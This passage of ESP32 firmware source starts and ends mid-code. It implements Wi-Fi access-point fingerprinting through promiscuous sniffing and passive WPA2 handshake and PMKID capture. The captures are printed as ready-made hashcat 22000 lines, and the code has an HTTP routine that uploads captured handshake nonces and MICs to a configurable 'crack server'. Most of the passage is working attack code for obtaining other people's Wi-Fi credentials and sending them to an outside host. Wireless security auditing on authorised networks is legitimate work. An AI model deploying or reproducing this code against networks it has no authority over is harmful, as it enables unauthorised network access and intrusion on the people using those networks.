        a->bssid[0],a->bssid[1],a->bssid[2],
        a->bssid[3],a->bssid[4],a->bssid[5],
        a->channel, a->rssi, enc, gen,
        a->ssid_len ? a->ssid : "(hidden)");

    if (a->wps) LOG_printf(C_YELLOW " WPS" C_RESET);
    if (a->vendor[0]) LOG_printf(C_MAGENTA " [%s]" C_RESET, a->vendor);
    if (a->he) {
        LOG_printf(C_GREEN " HE:MCS0-%d %dSS %dMHz", a->he_mcs_max, a->he_ss, a->he_ch_width);
        if (a->twt) LOG_printf(" TWT");
        LOG_printf(C_RESET);
    }
    LOG_printf("\n");
}

// Promiscuous callback for fingerprinting
static void fpCb(void *buf, wifi_promiscuous_pkt_type_t type) {
    if (!s_fpActive || type != WIFI_PKT_MGMT) return;
    wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t*)buf;
    const uint8_t *d = pkt->payload;
    uint16_t plen    = pkt->rx_ctrl.sig_len;
    if (plen < 36) return;

    // Only beacon (0x80) and probe response (0x50)
    uint8_t fc0 = d[0];
    if (fc0 != 0x80 && fc0 != 0x50) return;

    const uint8_t *bssid = d + 16; // addr3 = BSSID in beacon/probe-resp
    APInfo *a = fpFindOrAdd(bssid);
    if (!a) return;

    if (!a->seen) {
        a->seen = true;
        fpParseBeacon(a, d, plen, (int8_t)pkt->rx_ctrl.rssi);
        fpPrintAP(a);

        // Send compact AP record to S3 host
        // [bssid 6][ch 1][rssi 1][flags 1][ssid_len 1][ssid][he_info 4]
        uint8_t flags = (a->wpa2?0x01:0)|(a->wpa3?0x02:0)|(a->wps?0x04:0)|
                        (a->ht?0x08:0)|(a->vht?0x10:0)|(a->he?0x20:0)|(a->twt?0x40:0);
        uint8_t fbuf[6+1+1+1+1+32+4];
        uint8_t fidx = 0;
        memcpy(fbuf+fidx, bssid, 6); fidx+=6;
        fbuf[fidx++] = a->channel;
        fbuf[fidx++] = (uint8_t)(int8_t)a->rssi;
        fbuf[fidx++] = flags;
        fbuf[fidx++] = a->ssid_len;
        memcpy(fbuf+fidx, a->ssid, a->ssid_len); fidx+=a->ssid_len;
        fbuf[fidx++] = a->he_mcs_max;
        fbuf[fidx++] = a->he_ss;
        fbuf[fidx++] = (a->he_ch_width >> 8) & 0xFF;
        fbuf[fidx++] = a->he_ch_width & 0xFF;
        sendFrame(C5_RSP_AP_FINGER, fbuf, fidx);
    } else {
        // Update RSSI only
        a->rssi = (int8_t)pkt->rx_ctrl.rssi;
    }
}

struct FPArg { uint8_t channel; uint32_t durMs; bool hopAll; };

static void fpTaskFn(void *arg) {
    FPArg *cfg = (FPArg*)arg;
    fpResetAPs();

    static const uint8_t CH_2G[] = {1,2,3,4,5,6,7,8,9,10,11,12,13};
    static const uint8_t CH_5G[] = {36,40,44,48,52,56,60,64,100,104,108,112,116,120,124,128,132,136,140,144,149,153,157,161,165};
    const int N2G = sizeof(CH_2G);
    const int N5G = sizeof(CH_5G);

    esp_wifi_set_promiscuous(false);
    WiFi.mode(WIFI_STA);
    delay(100);

    wifi_promiscuous_filter_t f = {.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT};
    esp_wifi_set_promiscuous_filter(&f);
    esp_wifi_set_promiscuous_rx_cb(fpCb);
    esp_wifi_set_promiscuous(true);

    s_fpActive = true;
    unsigned long end = millis() + cfg->durMs;

    if (!cfg->hopAll) {
        // Stay on single channel
        uint8_t ch = cfg->channel;
        if (ch > 14) esp_wifi_set_band(WIFI_BAND_5G);
        else         esp_wifi_set_band(WIFI_BAND_2G);
        esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
        LOG_printf(C_BLUE "[fp] fingerprint ch=%d dur=%lus\n", ch, cfg->durMs/1000);

        while (!s_fpStop && millis() < end) vTaskDelay(pdMS_TO_TICKS(100));
    } else {
        // Channel hop — 500ms per channel, repeat until time expires
        LOG_printf(C_BLUE "[fp] channel scan dur=%lus\n", cfg->durMs/1000);
        while (!s_fpStop && millis() < end) {
            // 2.4 GHz
            esp_wifi_set_band(WIFI_BAND_2G);
            for (int i = 0; i < N2G && !s_fpStop && millis() < end; i++) {
                esp_wifi_set_channel(CH_2G[i], WIFI_SECOND_CHAN_NONE);
                vTaskDelay(pdMS_TO_TICKS(500));
            }
            // 5 GHz
            esp_wifi_set_band(WIFI_BAND_5G);
            for (int i = 0; i < N5G && !s_fpStop && millis() < end; i++) {
                esp_wifi_set_channel(CH_5G[i], WIFI_SECOND_CHAN_NONE);
                vTaskDelay(pdMS_TO_TICKS(400));
            }
        }
    }

    s_fpActive = false;
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_band(WIFI_BAND_2G);

    // Print summary
    LOG_printf(C_GREEN "[fp] scan complete: %d APs found\n", s_fpCount);
    for (int i = 0; i < s_fpCount; i++) fpPrintAP(&s_fpAPs[i]);

    vPortFree(cfg);
    s_fpTask = nullptr;
    vTaskDelete(nullptr);
}

static void handleApFinger(const uint8_t *p, uint8_t plen) {
    if (s_fpTask) { s_fpStop = true; unsigned long t=millis(); while(s_fpTask&&millis()-t<1000)delay(10); }
    FPArg *cfg = (FPArg*)pvPortMalloc(sizeof(FPArg));
    if (!cfg) { sendNack(C5_ERR_BUSY); return; }
    cfg->channel = plen > 0 ? p[0] : 6;
    cfg->durMs   = plen > 1 ? (uint32_t)p[1] * 1000 : 15000;
    cfg->hopAll  = false;
    s_fpStop = false;
    if (!taskCreate(fpTaskFn, "fp", 6144, cfg, 3, &s_fpTask)) return;
    sendAck();
}

static void handleChScan(const uint8_t *p, uint8_t plen) {
    if (s_fpTask) { s_fpStop = true; unsigned long t=millis(); while(s_fpTask&&millis()-t<1000)delay(10); }
    FPArg *cfg = (FPArg*)pvPortMalloc(sizeof(FPArg));
    if (!cfg) { sendNack(C5_ERR_BUSY); return; }
    cfg->channel = 1;
    cfg->durMs   = plen > 0 ? (uint32_t)p[0] * 1000 : 30000;
    cfg->hopAll  = true;
    s_fpStop = false;
    if (!taskCreate(fpTaskFn, "fp", 6144, cfg, 3, &s_fpTask)) return;
    sendAck();
}

static void handleFpStop() {
    s_fpStop = true;
    unsigned long t = millis();
    while (s_fpTask && millis()-t < 1000) delay(10);
    sendAck();
}

// =====================================================================
// WPA2 Handshake Capture
// Passively sniffs EAPOL frames on a channel and assembles 4-way HS.
// When complete (got ANonce from msg1 + SNonce+MIC from msg2),
// reports via Serial/BLE and sends C5_RSP_HANDSHAKE to host.
//
// EAPOL key frame layout (after 802.11 + LLC/SNAP headers):
//  [0]    version  (1=802.1X-2001)
//  [1]    type     (3=EAPOL-Key)
//  [2-3]  length
//  [4]    descriptor type (2=RSN, 254=WPA)
//  [5-6]  key info
//  [7-8]  key length
//  [9-16] replay counter
//  [17-48] key nonce (ANonce or SNonce)
//  [49-64] EAPOL-Key IV
//  [65-72] key RSC
//  [73-80] reserved
//  [81-96] key MIC
//  [97-98] key data length
//  [99+]  key data
//
// Key Info bits:
//   bit 3  = Install
//   bit 6  = ACK  (msg 1 and 3: AP→Client)
//   bit 7  = MIC  (msg 2,3,4)
//   bit 13 = Encrypted Key Data (msg 3)
// =====================================================================

struct HSSession {
    uint8_t  bssid[6];
    uint8_t  client[6];
    uint8_t  anonce[32];
    uint8_t  snonce[32];
    uint8_t  mic[16];
    uint8_t  pmkid[16];    // PMKID from EAPOL msg1 Key Data RSN IE
    bool     hasPmkid;
    uint8_t  ssid[33];
    uint8_t  ssid_len;
    // raw EAPOL msg2 (for hashcat -m 22000 format)
    uint8_t  eapol2[200];
    uint8_t  eapol2_len;
    bool     gotMsg1;   // have ANonce
    bool     gotMsg2;   // have SNonce + MIC
    bool     complete;
};

#define HS_MAX_SESSIONS 4
static HSSession  s_hsSessions[HS_MAX_SESSIONS];
static uint8_t    s_hsTargetBssid[6];
static bool       s_hsActive    = false;
static bool       s_hsStop      = false;
static uint8_t    s_hsChannel   = 1;
static volatile uint8_t s_hsEapolCh = 0;  // set by hsCb when EAPOL detected → lock hop
static TaskHandle_t s_hsTask    = nullptr;

// ---- hsCb packet queue — callback posts raw frames here, worker processes them ----
// Keeps hsCb ISR-safe: no LOG, no sendFrame, no WiFi API calls in callback context.
#define HS_PKT_MAX   400   // max raw 802.11 frame (EAPOL M2 ~150B + header + FCS padding)
#define HS_QUEUE_LEN  16   // deeper queue — 4-way HS has 4 frames in rapid succession

struct HsPkt {
    uint8_t  data[HS_PKT_MAX];
    uint16_t len;
    uint8_t  channel;
};
static QueueHandle_t    s_hsQueue      = nullptr;
static volatile bool    s_hsWorkerStop = false;
static SemaphoreHandle_t s_hsWorkerDone = nullptr;  // given by worker before vTaskDelete

// Find or create a session for this bssid+client pair
static HSSession* hsFindSession(const uint8_t *bssid, const uint8_t *client) {
    for (int i = 0; i < HS_MAX_SESSIONS; i++) {
        if (memcmp(s_hsSessions[i].bssid, bssid, 6) == 0 &&
            memcmp(s_hsSessions[i].client, client, 6) == 0)
            return &s_hsSessions[i];
    }
    // Find empty slot or oldest incomplete
    for (int i = 0; i < HS_MAX_SESSIONS; i++) {
        if (!s_hsSessions[i].gotMsg1 && !s_hsSessions[i].gotMsg2) {
            memset(&s_hsSessions[i], 0, sizeof(HSSession));
            memcpy(s_hsSessions[i].bssid,  bssid,  6);
            memcpy(s_hsSessions[i].client, client, 6);
            return &s_hsSessions[i];
        }
    }
    // Overwrite slot 0 as fallback
    memset(&s_hsSessions[0], 0, sizeof(HSSession));
    memcpy(s_hsSessions[0].bssid,  bssid,  6);
    memcpy(s_hsSessions[0].client, client, 6);
    return &s_hsSessions[0];
}

// =====================================================================
// HTTP Upload to crack server
// C5 must be connected to WiFi first (use 'connect' command).
// Server URL stored in s_crackServerUrl (set via 'crackserver <url>' command).
// =====================================================================
static char s_crackServerUrl[64] = {0}; // e.g. "192.168.1.100:8080"

// Convert bytes to hex string (caller provides buf of size len*2+1)
static void bytes_to_hex(const uint8_t *bytes, uint16_t len, char *out) {
    for (uint16_t i = 0; i < len; i++) {
        sprintf(out + i*2, "%02x", bytes[i]);
    }
    out[len*2] = 0;
}

static void httpPostCrack(const char *endpoint, const char *jsonBody, uint16_t bodyLen) {
    if (!wifiConnected || s_crackServerUrl[0] == 0) {
        LOG_printf(C_RED "[http] Not connected or no crack server set" C_RESET "\n");
        return;
    }

    // Parse host:port from s_crackServerUrl
    char host[48] = {0};
    uint16_t port = 8080;
    const char *colon = strchr(s_crackServerUrl, ':');
    if (colon) {
        strncpy(host, s_crackServerUrl, colon - s_crackServerUrl);
        port = (uint16_t)atoi(colon + 1);
    } else {
        strncpy(host, s_crackServerUrl, sizeof(host)-1);
    }

    // Open TCP connection
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) { LOG_printf(C_RED "[http] socket fail" C_RESET "\n"); return; }

    struct sockaddr_in srv = {};
    srv.sin_family = AF_INET;
    srv.sin_port   = htons(port);
    struct addrinfo hints = {}, *res = nullptr;
    hints.ai_family   = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    if (getaddrinfo(host, nullptr, &hints, &res) != 0 || !res) {
        LOG_printf(C_RED "[http] DNS fail for %s" C_RESET "\n", host);
        close(sock); return;
    }
    srv.sin_addr = ((struct sockaddr_in*)res->ai_addr)->sin_addr;
    freeaddrinfo(res);

    if (connect(sock, (struct sockaddr*)&srv, sizeof(srv)) < 0) {
        LOG_printf(C_RED "[http] connect fail to %s:%d" C_RESET "\n", host, port);
        close(sock); return;
    }

    // Build HTTP POST request
    char header[256];
    int hlen = snprintf(header, sizeof(header),
        "POST %s HTTP/1.1\r\n"
        "Host: %s:%d\r\n"
        "Content-Type: application/json\r\n"
        "Content-Length: %d\r\n"
        "Connection: close\r\n\r\n",
        endpoint, host, port, bodyLen);

    send(sock, header, hlen, 0);
    send(sock, jsonBody, bodyLen, 0);

    // Read response (just first 256 bytes for job_id)
    char resp[256] = {0};
    int n = recv(sock, resp, sizeof(resp)-1, 0);
    close(sock);

    if (n > 0) {
        // Find JSON body in response (after \r\n\r\n)
        char *body = strstr(resp, "\r\n\r\n");
        if (body) body += 4;
        else body = resp;
        LOG_printf(C_GREEN "[http] Server: %s" C_RESET "\n", body);
    } else {
        LOG_printf(C_RED "[http] No response" C_RESET "\n");
    }
}

static void hsReportSession(HSSession *s) {
    // Guard: reject empty/invalid sessions
    static const uint8_t zeros6[6]   = {0};
    static const uint8_t zeros16[16] = {0};
    static const uint8_t zeros32[32] = {0};
    if (memcmp(s->bssid,  zeros6,  6)  == 0) return;  // empty session
    if (memcmp(s->mic,    zeros16, 16) == 0) return;  // no MIC
    if (memcmp(s->snonce, zeros32, 32) == 0) return;  // M4 misidentified as M2 (SNonce=0)

    LOG_printf(C_GREEN C_BRIGHT "[hs] HANDSHAKE CAPTURED!" C_RESET "\n");
        // SSID fallback: cache → scan
    if (s->ssid_len == 0) {
        // Try fingerprint cache first (fast, no radio disruption)
        for (int fi = 0; fi < s_fpCount; fi++) {
            if (memcmp(s_fpAPs[fi].bssid, s->bssid, 6) == 0 && s_fpAPs[fi].ssid_len > 0) {
                s->ssid_len = s_fpAPs[fi].ssid_len;
                memcpy(s->ssid, s_fpAPs[fi].ssid, s->ssid_len);
                s->ssid[s->ssid_len] = 0;
                LOG_printf(C_CYAN "[hs] SSID from cache: %.*s\n" C_RESET, s->ssid_len, s->ssid);
                break;
            }
        }
    }
    if (s->ssid_len == 0) {
        // Fallback: quick scan
        esp_wifi_set_promiscuous(false);
        WiFi.mode(WIFI_STA);
        delay(50);
        int n = WiFi.scanNetworks(false, true, false, 200);
        for (int i = 0; i < n; i++) {
            uint8_t *b = WiFi.BSSID(i);
            if (b && memcmp(b, s->bssid, 6) == 0) {
                String ssid = WiFi.SSID(i);
                s->ssid_len = ssid.length() > 32 ? 32 : ssid.length();
                memcpy(s->ssid, ssid.c_str(), s->ssid_len);
                LOG_printf(C_CYAN "[hs] SSID from scan: %s\n" C_RESET, ssid.c_str());
                break;
            }
        }
        WiFi.scanDelete();
    }
    LOG_printf(C_GREEN "[hs] BSSID  : %02X:%02X:%02X:%02X:%02X:%02X" C_RESET "\n",
        s->bssid[0],s->bssid[1],s->bssid[2],
        s->bssid[3],s->bssid[4],s->bssid[5]);
    LOG_printf(C_GREEN "[hs] Client : %02X:%02X:%02X:%02X:%02X:%02X" C_RESET "\n",
        s->client[0],s->client[1],s->client[2],
        s->client[3],s->client[4],s->client[5]);
    LOG_printf(C_GREEN "[hs] SSID   : %.*s" C_RESET "\n", s->ssid_len, s->ssid);
    LOG_printf(C_YELLOW "[hs] ANonce : ");
    for (int i = 0; i < 32; i++) LOG_printf("%02X", s->anonce[i]);
    LOG_printf(C_RESET "\n" C_YELLOW "[hs] SNonce : ");
    for (int i = 0; i < 32; i++) LOG_printf("%02X", s->snonce[i]);
    LOG_printf(C_RESET "\n" C_YELLOW "[hs] MIC    : ");
    for (int i = 0; i < 16; i++) LOG_printf("%02X", s->mic[i]);
    LOG_printf(C_RESET "\n");

    // Print EAPOL2 hex (MIC already zeroed) for hashcat -m 22000
    if (s->eapol2_len > 0) {
        LOG_printf(C_YELLOW "[hs] EAPOL2 : ");
        for (int i = 0; i < s->eapol2_len; i++) LOG_printf("%02x", s->eapol2[i]);
        LOG_printf(C_RESET "\n");
    }

    // Print ready-to-use hc22000 line — single LOG_printf to avoid BLE packet split
    // Format: WPA*01*<MIC>*<BSSID>*<CLIENT>*<ESSID_HEX>*<ANONCE>*<EAPOL_MIC0>***
    {
        char bssid_s[13]  = {0};
        char client_s[13] = {0};
        char ssid_h[67]   = {0};
        char anonce_h[65] = {0};
        char mic_h[33]    = {0};
        char eapol_h[401] = {0};
        for (int i = 0; i < 6;  i++) sprintf(bssid_s  + i*2, "%02x", s->bssid[i]);
        for (int i = 0; i < 6;  i++) sprintf(client_s + i*2, "%02x", s->client[i]);
        for (int i = 0; i < s->ssid_len && i < 32; i++) sprintf(ssid_h + i*2, "%02x", s->ssid[i]);
        for (int i = 0; i < 32; i++) sprintf(anonce_h + i*2, "%02x", s->anonce[i]);
        for (int i = 0; i < 16; i++) sprintf(mic_h    + i*2, "%02x", s->mic[i]);
        for (int i = 0; i < s->eapol2_len; i++) sprintf(eapol_h + i*2, "%02x", s->eapol2[i]);
        // Single call — stays under 1024-byte BLE buffer (max ~630 chars)
        // Format: WPA*02*MIC*BSSID*CLIENT*ESSID_HEX*ANONCE*EAPOL*MESSAGEPAIR
        // TYPE=01=PMKID, TYPE=02=EAPOL handshake (per hc22000 spec)
        // MESSAGEPAIR=02: bit1=MP info, means "best handshake" (M1+M2 or M2+M3)
        LOG_printf("[HS22000] WPA*02*%s*%s*%s*%s*%s*%s*02\n",
            mic_h, bssid_s, client_s, ssid_h, anonce_h, eapol_h);
    }

    // Send to S3 host: [bssid 6][client 6][ssid_len][ssid][anonce 32][snonce 32][mic 16][eapol2_len][eapol2...]
    uint8_t buf[6+6+1+32+32+32+16+1+200 + 16];
    uint16_t idx = 0;
    memcpy(buf+idx, s->bssid,  6); idx += 6;
    memcpy(buf+idx, s->client, 6); idx += 6;
    buf[idx++] = s->ssid_len;
    memcpy(buf+idx, s->ssid, s->ssid_len); idx += s->ssid_len;
    memcpy(buf+idx, s->anonce, 32); idx += 32;
    memcpy(buf+idx, s->snonce, 32); idx += 32;
    memcpy(buf+idx, s->mic,    16); idx += 16;
    buf[idx++] = s->eapol2_len;
    memcpy(buf+idx, s->eapol2, s->eapol2_len); idx += s->eapol2_len;
    sendFrame(C5_RSP_HANDSHAKE, buf, idx);

    // Upload to crack server if configured
    if (s_crackServerUrl[0] != 0 && wifiConnected) {
        char anonce_hex[65], snonce_hex[65], mic_hex[33], eapol_hex[257];
        char bssid_str[20], client_str[20], ssid_hex[67];

        bytes_to_hex(s->anonce,  32, anonce_hex);
        bytes_to_hex(s->snonce,  32, snonce_hex);
        bytes_to_hex(s->mic,     16, mic_hex);
        bytes_to_hex(s->eapol2, s->eapol2_len < 128 ? s->eapol2_len : 128, eapol_hex);
        bytes_to_hex(s->ssid, s->ssid_len, ssid_hex);

        snprintf(bssid_str,  sizeof(bssid_str),  "%02x:%02x:%02x:%02x:%02x:%02x",
            s->bssid[0],s->bssid[1],s->bssid[2],s->bssid[3],s->bssid[4],s->bssid[5]);
        snprintf(client_str, sizeof(client_str), "%02x:%02x:%02x:%02x:%02x:%02x",
            s->client[0],s->client[1],s->client[2],s->client[3],s->client[4],s->client[5]);

        char json[640];
        int jlen = snprintf(json, sizeof(json),
            "{\"bssid\":\"%s\",\"client\":\"%s\","
            "\"ssid\":\"%s\","
            "\"anonce\":\"%s\",\"snonce\":\"%s\","
            "\"mic\":\"%s\",\"eapol\":\"%s\"}",
            bssid_str, client_str, ssid_hex,
            anonce_hex, snonce_hex, mic_hex, eapol_hex);

        LOG_printf(C_CYAN "[http] Uploading handshake to crack server..." C_RESET "\n");
        httpPostCrack("/crack/handshake", json, jlen);
    }
}

// Promiscuous callback — LIGHTWEIGHT: only enqueue raw frame, no I/O, no WiFi API calls.
// All processing happens in hsWorkerFn (worker task context, safe for blocking ops).
static void hsCb(void *buf, wifi_promiscuous_pkt_type_t type) {
    if (!s_hsActive || !s_hsQueue) return;
    if (type != WIFI_PKT_DATA && type != WIFI_PKT_MISC) return;

    wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t*)buf;
    uint16_t plen = pkt->rx_ctrl.sig_len;
    if (plen < 32) return;
    if (plen > HS_PKT_MAX) plen = HS_PKT_MAX;  // truncate oversized, don't drop

    // Quick pre-filter: must be a Data frame
    if ((pkt->payload[0] & 0x0C) != 0x08) return;

    // EAPOL pre-filter: scan for 0x88 0x8E within first 48 bytes after 802.11 header
    // This avoids queuing non-EAPOL data (TCP/UDP/ARP) which would overflow the queue
    // and cause M2 to be dropped on busy networks.
    {
        uint8_t subtype = (pkt->payload[0] >> 4) & 0x0F;
        uint8_t hdrLen  = (subtype & 0x08) ? 26 : 24;
        if (plen < (uint16_t)(hdrLen + 8)) return;
        const uint8_t *pl = pkt->payload + hdrLen;
        // LLC/SNAP path (most common): AA AA 03 xx xx xx 88 8E
        bool isEapol = (pl[0] == 0xAA && pl[1] == 0xAA && pl[2] == 0x03 &&
                        pl[6] == 0x88 && pl[7] == 0x8E);
        // Fallback: scan first 20 bytes for 88 8E
        if (!isEapol) {
            uint16_t rem = plen - hdrLen;
            for (int i = 0; i <= (int)rem - 2 && i < 20; i++) {
                if (pl[i] == 0x88 && pl[i+1] == 0x8E) { isEapol = true; break; }
            }
        }
        if (!isEapol) return;  // not EAPOL — skip entirely, don't waste queue slot
    }

    HsPkt *item = (HsPkt*)pvPortMalloc(sizeof(HsPkt));
    if (!item) return;

    item->len     = plen;
    item->channel = pkt->rx_ctrl.channel;
    memcpy(item->data, pkt->payload, plen);

    BaseType_t hp = pdFALSE;
    if (xQueueSendFromISR(s_hsQueue, &item, &hp) != pdTRUE) {
        vPortFree(item);
    } else {
        // Signal channel to hop-lock task (atomic, ISR-safe)
        if (s_hsEapolCh == 0) s_hsEapolCh = pkt->rx_ctrl.channel;
    }
}

// =====================================================================
// hsWorkerFn — drains s_hsQueue, does all EAPOL parsing + reporting
// Runs in its own task (started/stopped alongside hsTaskFn).
// All blocking I/O (LOG, sendFrame, httpPost) is safe here.
// =====================================================================
static void hsWorkerFn(void *) {
    while (true) {
        HsPkt *item = nullptr;
        if (xQueueReceive(s_hsQueue, &item, pdMS_TO_TICKS(50)) != pdTRUE) {
            if (s_hsWorkerStop) break;
            continue;
        }

        const uint8_t *d    = item->data;
        uint16_t       plen = item->len;
        uint8_t        ch   = item->channel;

        uint8_t fc0 = d[0], fc1 = d[1];
        bool toDS   = (fc1 & 0x01) != 0;
        bool fromDS = (fc1 & 0x02) != 0;

        const uint8_t *addr1 = d + 4;
        const uint8_t *addr2 = d + 10;
        const uint8_t *addr3 = d + 16;
        const uint8_t *bssid, *src, *dst;

        if (toDS && !fromDS) {
            bssid = addr1; src = addr2; dst = addr3;
        } else if (!toDS && fromDS) {
            dst = addr1; bssid = addr2; src = addr3;
        } else {
            bssid = addr3; src = addr2; dst = addr1;
        }

        bool anyBssid = (s_hsTargetBssid[0] == 0 && s_hsTargetBssid[1] == 0 &&
                         s_hsTargetBssid[2] == 0 && s_hsTargetBssid[3] == 0 &&
                         s_hsTargetBssid[4] == 0 && s_hsTargetBssid[5] == 0);
        if (!anyBssid && memcmp(bssid, s_hsTargetBssid, 6) != 0) { vPortFree(item); continue; }

        uint8_t subtype = (fc0 >> 4) & 0x0F;
        uint8_t hdrLen  = (subtype & 0x08) ? 26 : 24;
        if (plen < (uint16_t)(hdrLen + 10)) { vPortFree(item); continue; }

        const uint8_t *payload = d + hdrLen;
        uint16_t payLen = plen - hdrLen;
        int eapolOff = -1;

        if (payLen >= 8 && payload[0] == 0xAA && payload[1] == 0xAA && payload[2] == 0x03) {
            if (payload[6] == 0x88 && payload[7] == 0x8E) eapolOff = 8;
        }
        if (eapolOff < 0) {
            for (int i = 0; i <= (int)payLen - 2 && i < 20; i++) {
                if (payload[i] == 0x88 && payload[i+1] == 0x8E) { eapolOff = i + 2; break; }
            }
        }
        if (eapolOff < 0) { vPortFree(item); continue; }

        const uint8_t *eapol = payload + eapolOff;
        int eapol_rem = (int)payLen - eapolOff;

        // eapol[0]=ver(01), [1]=type(03=EAPOL-Key), [2-3]=body_len
        if (eapol_rem < 5 || eapol[1] != 0x03) { vPortFree(item); continue; }

        // Truncate to declared EAPOL body length (strips 802.11 FCS/padding)
        {
            int body_total = 4 + (int)(((uint16_t)eapol[2] << 8) | eapol[3]);
            if (eapol_rem > body_total) eapol_rem = body_total;
        }

        // Offsets from eapol[0] (EAPOL version byte) — per IEEE 802.1X-2004 Table 11-7:
        //   [0-3]   EAPOL header (ver/type/len)
        //   [4]     Key Descriptor Type
        //   [5-6]   Key Info  (ACK=bit7→[6]&0x80, MIC=bit8→[5]&0x01, ENC=bit12→[5]&0x10)
        //   [7-8]   Key Length
        //   [9-16]  Replay Counter (8B)
        //   [17-48] Key Nonce (32B)
        //   [49-64] EAPOL-Key IV (16B)
        //   [65-72] RSC (8B)
        //   [73-80] Key ID / Reserved (8B)
        //   [81-96] Key MIC (16B)
        //   [97-98] Key Data Length (2B)
        //   [99+]   Key Data

        if (eapol_rem < 99) {
            LOG_printf(C_YELLOW "[hs] short EAPOL-Key (%d B), skip\n", eapol_rem);
            vPortFree(item); continue;
        }

        // Key Info: eapol[5]=high byte, eapol[6]=low byte
        // ACK  = bit 7  → eapol[6] & 0x80
        // MIC  = bit 8  → eapol[5] & 0x01
        // ENC  = bit 12 → eapol[5] & 0x10
        bool key_ack = (eapol[6] & 0x80) != 0;
        bool key_mic = (eapol[5] & 0x01) != 0;
        bool key_enc = (eapol[5] & 0x10) != 0;

        const uint8_t *nonce       = eapol + 17;   // Key Nonce at byte 17 (from ver byte)
        const uint8_t *key_mic_ptr = eapol + 81;   // MIC at byte 81 (from ver byte) ✓

        const uint8_t *client_mac = toDS ? src : dst;
        if (!client_mac || (client_mac[0] & 0x01)) { vPortFree(item); continue; }

        LOG_printf(C_WHITE "[hs] EAPOL-Key ch=%d ack=%d mic=%d enc=%d "
            "bssid=%02X:%02X:%02X:%02X:%02X:%02X "
            "client=%02X:%02X:%02X:%02X:%02X:%02X\n",
            ch, key_ack, key_mic, key_enc,
            bssid[0],bssid[1],bssid[2],bssid[3],bssid[4],bssid[5],
            client_mac[0],client_mac[1],client_mac[2],
            client_mac[3],client_mac[4],client_mac[5]);

        HSSession *s = hsFindSession(bssid, client_mac);

        if (key_ack && !key_mic && !key_enc) {
            // M1: AP → Client
            memcpy(s->anonce, nonce, 32);
            s->gotMsg1 = true; s->gotMsg2 = false; s->complete = false;

            // Extract PMKID from Key Data
            s->hasPmkid = false;
            if (eapol_rem >= 99) {
                uint16_t kdLen = ((uint16_t)eapol[97] << 8) | eapol[98];
                if (kdLen > 0 && (int)(eapol_rem - 99) >= (int)kdLen) {
                    const uint8_t *kd = eapol + 99;
                    for (int ki = 0; ki + 22 <= (int)kdLen; ki++) {
                        if (kd[ki]==0xDD && kd[ki+1]==0x14 &&
                            kd[ki+2]==0x00 && kd[ki+3]==0x0F &&
                            kd[ki+4]==0xAC && kd[ki+5]==0x04) {
                            memcpy(s->pmkid, kd + ki + 6, 16);
                            s->hasPmkid = true; break;
                        }
                    }
                }
            }

            if (s->hasPmkid) {
                // Check fingerprint cache: if AP is WPA3-only, PMKID cannot be
                // cracked with hashcat -m 22000 (SAE PMK not derived from passphrase)
                bool wpa3Only = false;
                for (int fi = 0; fi < s_fpCount; fi++) {
                    if (memcmp(s_fpAPs[fi].bssid, bssid, 6) == 0) {
                        if (s_fpAPs[fi].wpa3 && !s_fpAPs[fi].wpa2) wpa3Only = true;
                        break;
                    }
                }
                if (wpa3Only) {
                    LOG_printf(C_YELLOW "[hs] PMKID: AP is WPA3-SAE only — PMKID not crackable with PSK method\n");
                }
                char p_pmkid[33] = {0};
                char p_bssid[13] = {0};
                char p_cli[13]   = {0};
                char p_ssid[67]  = {0};
                for (int i = 0; i < 16; i++) sprintf(p_pmkid + i*2, "%02x", s->pmkid[i]);
                for (int i = 0; i < 6;  i++) sprintf(p_bssid + i*2, "%02x", bssid[i]);
                for (int i = 0; i < 6;  i++) sprintf(p_cli   + i*2, "%02x", client_mac[i]);
                for (int i = 0; i < s->ssid_len && i < 32; i++) sprintf(p_ssid + i*2, "%02x", s->ssid[i]);
                LOG_printf(C_GREEN C_BRIGHT "[hs] PMKID: %s\n" C_RESET, p_pmkid);
                LOG_printf(C_YELLOW "[hs] hashcat: %s*%s*%s*%s\n", p_pmkid, p_bssid, p_cli, p_ssid);

                uint8_t pbuf[6+6+16+1+32]; uint16_t pidx = 0;
                memcpy(pbuf+pidx, bssid,      6); pidx+=6;
                memcpy(pbuf+pidx, client_mac, 6); pidx+=6;
                memcpy(pbuf+pidx, s->pmkid,  16); pidx+=16;
                pbuf[pidx++] = s->ssid_len;
                memcpy(pbuf+pidx, s->ssid, s->ssid_len); pidx+=s->ssid_len;
                sendFrame(C5_RSP_PMKID, pbuf, pidx);
            } else {
                LOG_printf(C_CYAN "[hs] M1 ANonce saved\n");
            }

        } else if (!key_ack && key_mic && !key_enc) {
            // M2 (has Key Data) or M4 (no Key Data — just an ACK)
            // Distinguish by Key Data Length at eapol[89-90]
            uint16_t kdLen = (eapol_rem >= 99) ?
                (((uint16_t)eapol[97] << 8) | eapol[98]) : 0;
            if (kdLen == 0) {
                LOG_printf(C_CYAN "[hs] M4 (confirm, skip)\n");
                vPortFree(item); continue;
            }

            // M2: Client → AP
            // EAPOL-Key offsets from eapol[0]:
            //   [0-3] header  [4] desc  [5-6] keyinfo  [7-8] keylen
            //   [9-16] replay(8B)  [17-48] SNonce(32B)
            //   [49-64] IV(16B)  [65-72] RSC(8B)  [73-80] reserved(8B)
            //   [81-96] MIC(16B)  [97-98] KDLen  [99+] KeyData
            memcpy(s->snonce, nonce, 32);
            memcpy(s->mic, key_mic_ptr, 16);
            uint16_t copy_len = (uint16_t)eapol_rem < 200 ? (uint16_t)eapol_rem : 200;
            memcpy(s->eapol2, eapol, copy_len);
            memset(s->eapol2 + 81, 0, 16);    // zero MIC field at offset 81
            s->eapol2_len = (uint8_t)copy_len;
            s->gotMsg2 = true;

            if (s->gotMsg1) {
                s->complete = true;
                LOG_printf(C_GREEN "[hs] M2 — HANDSHAKE COMPLETE (ANonce from M1)\n");
                hsReportSession(s);
                s->gotMsg1 = s->gotMsg2 = false; s->complete = false;
            } else {
                LOG_printf(C_YELLOW "[hs] M2 kept — waiting ANonce from M3\n");
            }

        } else if (key_ack && key_mic && key_enc) {
            // M3: AP → Client — same ANonce as M1
            memcpy(s->anonce, nonce, 32);
